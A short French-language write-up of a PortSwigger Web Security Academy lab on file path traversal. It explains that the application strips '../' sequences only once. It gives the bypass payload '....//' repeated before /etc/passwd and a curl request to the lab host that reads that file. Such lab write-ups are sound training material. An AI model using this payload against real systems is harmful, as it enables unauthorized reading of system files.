---
icon: folder-tree
---

# File path traversal — Séquences de traversal supprimées sans traitement récursif

### File path traversal, traversal sequences stripped non-recursively

{% embed url="https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively" %}

Un payload fonctionnel utilise donc des chaînes telles que :

Comme le code enlève directement les occurrences `../`, il est possible de contourner ce mécanisme en **doublant les points et les barres**. Lorsque la séquence filtrée est retirée, il en reste toujours une partie exploitable.

L’objectif est de récupérer le contenu du fichier **/etc/passwd**.

L’application supprime les séquences de traversal (`../`) fournies par l’utilisateur, mais ne le fait **pas de manière récursive**.

```bash
....//....//....//....//etc/passwd
```

Exemple avec **curl** :

{% code overflow="wrap" %}
```bash
curl 'https://0ae0005c04ab83ac82531f6d002300a2.web-security-academy.net/image?filename=....//....//....//....//....//etc/passwd'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (252).png" alt=""><figcaption></figcaption></figure>
